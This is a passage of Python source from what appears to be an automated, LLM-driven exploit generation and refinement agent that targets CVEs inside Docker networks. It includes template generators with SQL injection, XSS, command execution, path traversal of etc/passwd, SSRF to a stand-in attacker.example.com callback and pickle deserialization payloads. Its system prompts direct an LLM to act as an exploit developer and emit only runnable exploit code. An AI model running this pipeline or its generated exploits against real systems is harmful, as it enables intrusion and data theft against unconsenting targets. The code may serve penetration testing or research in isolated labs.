                    attempt_history=[],
                    cve_id=cve_id,
                    vulnerability_type=vulnerability_type,
                    analysis_context=analysis,
                )

            # Technique blacklist for the new session
            technique_blacklist = technique_tracker.get_tried_techniques(vulnerability_type)

            # ── Primary: Fresh agentic session with seed ──

            # description fallback: use vulnerability_description (new field from Fix A),
            # then exploit_strategy if it's empty.
            description = (
                analysis.get("vulnerability_description")
                or analysis.get("exploit_strategy", "")
            )
            refined_exploit = None
            session_summary_dict = None
            target_unreachable = False

            if (AGENTIC_AVAILABLE
                    and self.docker_client is not None
                    and self.settings.agent.enable_agentic_generation):
                self.logger.info("starting_fresh_agentic_session_for_refinement", iteration=iteration)
                if trace_record and workflow_id:
                    trace_record(
                        workflow_id,
                        "refinement_agentic",
                        iteration=iteration,
                        error_type=failure_analysis.error_type.value if failure_analysis else "",
                    )
                try:
                    from src.agents.specialized_exploits.budget_scaler import steps_for_complexity
                    adjusted_steps = steps_for_complexity(
                        base_steps=self.settings.agent.agentic_max_steps,
                        vulnerability_type=vulnerability_type,
                        cvss_score=float(analysis.get("cvss_score", 0)) if analysis else 0.0,
                        attack_complexity=str(analysis.get("attack_complexity", "")) if analysis else "",
                        is_multi_step=bool(analysis.get("is_multi_step")) if analysis else False,
                        num_stages=len(analysis.get("exploit_stages") or []) if analysis else 0,
                    )
                    agentic = AgenticExploitGenerator(
                        docker_client=self.docker_client,
                        max_steps=adjusted_steps,
                        total_timeout=self.settings.agent.agentic_total_timeout,
                        network_name=workflow_network,
                    )
                    # Pass reconnaissance from the richest prior session so that
                    # if the pre-flight check fails intermittently, the new session
                    # can still probe normally (see Fix B / prior_reconnaissance override).
                    prior_reconn = prev_summary.reconnaissance if prev_summary else []
                    result = await agentic.generate(
                        cve_id=cve_id,
                        description=description,
                        vulnerability_type=vulnerability_type,
                        target_url=target_url,
                        analysis=analysis,
                        prior_learnings=prior_learnings,
                        technique_blacklist=technique_blacklist if isinstance(technique_blacklist, list) else [],
                        prior_reconnaissance=prior_reconn,
                        workflow_id=workflow_id,
                        gui_run_id=gui_run_id,
                    )

                    if result.get("exploit") and result["exploit"].get("code"):
                        refined_exploit = result["exploit"]
                        refined_exploit["notes"] = (
                            f"Agentic refinement iteration {iteration}"
                        )
                        refined_exploit["generation_method"] = "agentic_refinement"

                    summary = result.get("session_summary")
                    if summary and workflow_id:
                        self.workflow_session_summaries.setdefault(workflow_id, []).append(summary)
                        session_summary_dict = summary.to_dict() if hasattr(summary, "to_dict") else None

                    if result.get("target_unreachable"):
                        target_unreachable = True

                except Exception as e:
                    self.logger.warning("agentic_refinement_failed", error=str(e))

            # ── Fallback: one-shot LLM refinement ──

            if refined_exploit is None:
                self.logger.info("falling_back_to_oneshot_refinement")
                if trace_record and workflow_id:
                    trace_record(
                        workflow_id,
                        "refinement_fallback",
                        iteration=iteration,
                        reason="agentic_returned_no_exploit",
                    )
                if failure_analysis and prior_learnings:
                    # Wrap the seed in a code-generation frame so the one-shot LLM
                    # receives a proper instruction instead of a raw briefing document.
                    code_gen_prompt = prompt_builder.build_oneshot_code_generation_prompt(
                        seed=prior_learnings,
                        cve_id=cve_id or "",
                        vulnerability_type=vulnerability_type,
                    )
                    refined_code = await self._call_llm_for_refinement(code_gen_prompt)
                    if trace_record and workflow_id:
                        trace_record(
                            workflow_id,
                            "refinement_oneshot",
                            iteration=iteration,
                            got_code=bool(refined_code and refined_code.strip()),
                            code_length=len(refined_code) if refined_code else 0,
                        )
                    if refined_code and refined_code.strip():
                        refined_exploit = {
                            "code": refined_code,
                            "language": previous_exploit.get("language", "python"),
                            "type": vulnerability_type,
                            "notes": f"One-shot refinement (attempt {iteration})",
                            "generation_method": "iterative_feedback",
                        }
                    else:
                        self.logger.warning(
                            "oneshot_refinement_returned_empty_code",
                            cve_id=cve_id,
                            iteration=iteration,
                        )
                else:
                    refined_exploit = await self._refine_with_structured_feedback(
                        cve_id, exploit_code, validation_feedback, attempt_history,
                    )

            # ── Last resort: keep the previous exploit so orchestrator has code ──
            # If every path above produced nothing, return the previous exploit unchanged
            # rather than an empty/None payload.  This guarantees the orchestrator
            # always has something to validate in the next cycle.
            if refined_exploit is None or not refined_exploit.get("code", "").strip():
                self.logger.warning(
                    "all_refinement_paths_returned_no_code_keeping_previous",
                    cve_id=cve_id,
                    iteration=iteration,
                )
                if trace_record and workflow_id:
                    trace_record(
                        workflow_id,
                        "refinement_keeping_previous",
                        iteration=iteration,
                        reason="all_paths_returned_no_code",
                    )
                refined_exploit = previous_exploit

            response_payload = {
                "cve_id": cve_id,
                "workflow_id": workflow_id,
                "exploit": refined_exploit,
                "iteration": iteration,
            }
            if session_summary_dict:
                response_payload["session_summary"] = session_summary_dict
            if target_unreachable:
                response_payload["target_unreachable"] = True

            return message.create_response(self.agent_id, response_payload)

        except Exception as e:
            self.logger.error("refinement_failed", error=str(e), cve_id=cve_id)
            return message.create_response(
                self.agent_id,
                {"cve_id": cve_id, "workflow_id": workflow_id},
                error={"message": str(e), "type": type(e).__name__},
            )

    def _extract_techniques_from_code(self, code: str, vuln_type: str) -> List[str]:
        """Extract techniques used in exploit code for tracking."""
        techniques = []

        # Vulnerability-specific technique detection
        if vuln_type == "sql_injection":
            if "UNION" in code.upper():
                techniques.append("union_based")
            if "SLEEP" in code.upper() or "pg_sleep" in code or "WAITFOR DELAY" in code.upper():
                techniques.append("time_based_blind")
            if "extractvalue" in code.lower() or "updatexml" in code.lower():
                techniques.append("error_based")
        elif vuln_type == "xss":
            if "<script>" in code.lower():
                techniques.append("script_tag")
            if "onerror" in code.lower() or "onload" in code.lower():
                techniques.append("event_handler")
            if "<svg" in code.lower():
                techniques.append("svg_payload")
        elif vuln_type == "command_injection":
            if ";" in code or "&&" in code or "||" in code:
                techniques.append("command_chaining")
            if "`" in code or "$(" in code:
                techniques.append("command_substitution")

        return techniques

    def _calculate_feedback_score(self, feedback: ExecutionFeedback) -> float:
        """Calculate improvement score from execution feedback."""
        score = 0.0

        if feedback.success:
            return 1.0

        # Partial credit for progress indicators
        if feedback.exit_code == 0:
            score += 0.3

        if feedback.success_indicators_found:
            score += min(0.4, len(feedback.success_indicators_found) * 0.1)

        # Penalize errors
        if "error" in feedback.stdout.lower() or "exception" in feedback.stdout.lower():
            score -= 0.2

        return max(0.0, min(1.0, score))

    async def _call_llm_for_refinement(self, prompt: str) -> str:
        """Call LLM with refinement prompt and return ONLY executable Python code.

        The system prompt mandates code-only output so the one-shot fallback
        never returns markdown prose that causes syntax errors downstream.
        Post-processing strips any lingering markdown fences.
        """
        if not self.llm_client:
            raise GenerationException("LLM client not available for refinement")

        import re as _re
        from langchain_core.messages import HumanMessage, SystemMessage

        result = await self.llm_client.ainvoke([
            SystemMessage(
                content=(
                    "You are an expert exploit developer. "
                    "Generate ONLY executable Python code with NO prose, NO markdown, "
                    "NO explanations outside code comments. "
                    "The output must be a complete, runnable Python script."
                )
            ),
            HumanMessage(
                content=(
                    prompt
                    + "\n\n---\nGenerate the complete Python exploit code now. "
                    "Return ONLY the Python code. "
                    "Do NOT include markdown code fences, prose, or explanations outside of code comments."
                )
            ),
        ])
        content = result.content if hasattr(result, "content") else str(result)

        # Strip any markdown fences the LLM may have emitted despite the instruction
        content = _re.sub(r"^```(?:python)?\s*\n?", "", content.strip(), flags=_re.MULTILINE)
        content = _re.sub(r"\n?```\s*$", "", content.strip(), flags=_re.MULTILINE)

        return content.strip()

    async def _refine_with_structured_feedback(
        self,
        cve_id: str,
        exploit_code: str,
        validation_feedback: dict,
        attempt_history: list,
    ) -> dict:
        """Refine exploit using structured feedback (fallback method)."""
        if not self.llm_client:
            self.logger.error("no_llm_cannot_refine", cve_id=cve_id)
            return {
                "code": exploit_code,
                "notes": "Refinement requires LLM (unavailable)",
            }

        from langchain_core.prompts import ChatPromptTemplate

        # Build context from attempt history
        history_context = "First attempt" if not attempt_history else "\n".join([
            f"**Attempt {i+1}**: {attempt.get('error_type', 'unknown')} - "
            f"{attempt.get('error_message', 'no details')[:150]}"
            for i, attempt in enumerate(attempt_history[-3:])
        ])

        # Extract feedback details
        success = validation_feedback.get("success", False)
        logs = validation_feedback.get("logs", "No logs available")
        evidence = validation_feedback.get("evidence", {})
        exit_code = evidence.get("exit_code", -1)

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an expert exploit developer refining code based on execution feedback.
Focus on fixing specific errors and learning from previous attempts."""),
            ("user", """## Current Exploit Code
```python
{exploit_code}
```

## Validation Feedback
**Success**: {success}
**Exit Code**: {exit_code}
**Logs** (last 1000 chars):
```
{logs}
```

## Previous Attempts
{history}

## Task
Refine the exploit to fix the issues identified in the validation feedback.
DO NOT repeat approaches that failed in previous attempts.

Generate the COMPLETE refined exploit code. Return ONLY the code, no explanations."""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "exploit_code": exploit_code[:3000],
                "success": success,
                "exit_code": exit_code,
                "logs": logs[-1000:] if logs else "No output",
                "history": history_context,
            })

            content = result.content if hasattr(result, 'content') else str(result)

            self.logger.info(
                "structured_refinement_completed",
                cve_id=cve_id,
            )

            return {
                "code": content,
                "language": "python",
                "notes": f"Refined using structured feedback",
                "refinement_type": "structured_feedback",
            }
        except Exception as e:
            self.logger.error("structured_refinement_failed", error=str(e), cve_id=cve_id)
            # Return original code on error
            return {
                "code": exploit_code,
                "notes": f"Refinement failed: {e}",
            }

    def cleanup_workflow_state(self, workflow_id: str) -> None:
        """
        Clean up workflow-specific state after workflow completion.

        Removes technique trackers and session summaries for the completed
        workflow to free memory.  Called by the orchestrator when a workflow
        reaches a terminal state (completed, failed, or cancelled).
        """
        if workflow_id in self.workflow_technique_trackers:
            del self.workflow_technique_trackers[workflow_id]
        if workflow_id in self.workflow_session_summaries:
            del self.workflow_session_summaries[workflow_id]
        self.logger.info("cleaned_workflow_state", workflow_id=workflow_id)

    def _generate_sqli_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SQL injection exploit from template."""
        # Extract info from analysis
        description = analysis.get("exploit_strategy", "SQL Injection")

        # Common SQLi payloads
        payload = "' OR '1'='1"
        param = "id"  # Common parameter
        success_check = "'admin' in response.text or 'root' in response.text"

        code = ExploitTemplate.SQL_INJECTION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            payload=payload,
            param=param,
            success_check=success_check,
        )

        return {
            "code": code,
            "language": "python",
            "type": "sql_injection",
            "usage": f"python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_URL and VULNERABLE_PARAM as needed",
        }

    def _generate_xss_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate XSS exploit from template."""
        payload = "<script>alert('XSS')</script>"
        param = "comment"

        code = ExploitTemplate.XSS.format(
            cve_id=cve_id,
            target_url=target_url,
            payload=payload,
            param=param,
        )

        return {
            "code": code,
            "language": "html",
            "type": "xss",
            "usage": "Open exploit.html in browser",
            "dependencies": [],
            "notes": "Configure target URL in the HTML file",
        }

    def _generate_rce_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate RCE exploit from template."""
        description = analysis.get("exploit_strategy", "Remote Code Execution")
        command = "id"  # Safe test command
        param = "cmd"

        code = ExploitTemplate.RCE.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            command=command,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "rce",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify COMMAND to execute different commands",
        }

    def _generate_directory_traversal_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate directory traversal exploit from template."""
        description = analysis.get("exploit_strategy", "Directory Traversal")
        target_file = "etc/passwd"  # Common target
        param = "file"  # Common parameter name

        code = ExploitTemplate.DIRECTORY_TRAVERSAL.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            target_file=target_file,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "directory_traversal",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify TARGET_FILE to read different files",
        }

    def _generate_ssrf_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate SSRF exploit from template."""
        description = analysis.get("exploit_strategy", "Server-Side Request Forgery")
        callback_url = "http://attacker.example.com/callback"  # Placeholder
        param = "url"  # Common parameter name

        code = ExploitTemplate.SSRF.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            callback_url=callback_url,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "ssrf",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Modify CALLBACK_URL for external verification",
        }

    def _generate_deserialization_exploit(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate deserialization exploit from template."""
        description = analysis.get("exploit_strategy", "Unsafe Deserialization")
        param = "data"  # Common parameter name

        code = ExploitTemplate.DESERIALIZATION.format(
            cve_id=cve_id,
            target_url=target_url,
            description=description,
            param=param,
        )

        return {
            "code": code,
            "language": "python",
            "type": "deserialization",
            "usage": "python exploit.py",
            "dependencies": ["requests"],
            "notes": "Payload uses pickle serialization - modify for other formats",
        }

    async def _generate_with_llm(
        self,
        cve_id: str,
        analysis: dict,
        target_url: str,
    ) -> dict:
        """Generate exploit using LLM for complex vulnerabilities."""
        if not self.llm_client:
            raise GenerationException("LLM not available for complex exploit generation")

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an expert exploit developer creating proof-of-concept exploits.
Generate working exploit code that is:
- Well-documented
- Uses ethical hacking practices
- Includes error handling
- Has clear usage instructions"""),
            ("user", """Create a proof-of-concept exploit for:

CVE ID: {cve_id}
Vulnerability Type: {vuln_type}
Attack Strategy: {strategy}
Attack Vectors: {vectors}
Target URL: {target_url}

Generate complete exploit code with:
1. Proper imports and setup
2. Clear documentation
3. Error handling
4. Usage instructions

Provide the exploit in the language best suited for this vulnerability (Python, JavaScript, Bash, etc.).
"""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "cve_id": cve_id,
                "vuln_type": analysis.get("vulnerability_type", "unknown"),
                "strategy": analysis.get("exploit_strategy", ""),
                "vectors": str(analysis.get("attack_vectors", [])),
                "target_url": target_url,
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",  # Default
                "type": analysis.get("vulnerability_type", "unknown"),
                "usage": "See code comments",
                "dependencies": [],
                "notes": "LLM-generated exploit - review before use",
            }

        except Exception as e:
            self.logger.error("llm_generation_failed", error=str(e))
            raise GenerationException(f"Failed to generate exploit with LLM: {e}")

    async def _refine_with_llm(
        self,
        cve_id: str,
        exploit_code: str,
        feedback: dict,
    ) -> dict:
        """Refine exploit based on validation feedback."""
        if not self.llm_client:
            # Return original if no LLM
            return {
                "code": exploit_code,
                "notes": "Refinement requires LLM (not available)",
            }

        from langchain_core.prompts import ChatPromptTemplate

        prompt = ChatPromptTemplate.from_messages([
            ("system", """You are an exploit developer refining exploit code based on testing feedback."""),
            ("user", """Refine this exploit code:

```
{exploit_code}
```

Validation Feedback:
{feedback}

Improve the exploit to address the feedback. Return the complete refined exploit code."""),
        ])

        chain = prompt | self.llm_client

        try:
            result = await chain.ainvoke({
                "exploit_code": exploit_code[:4000],
                "feedback": str(feedback),
            })

            content = result.content if hasattr(result, 'content') else str(result)

            return {
                "code": content,
                "language": "python",
                "notes": "Refined based on validation feedback",
            }

        except Exception as e:
            self.logger.error("refinement_llm_failed", error=str(e))
            return {
                "code": exploit_code,
                "notes": f"Refinement failed: {e}",
            }
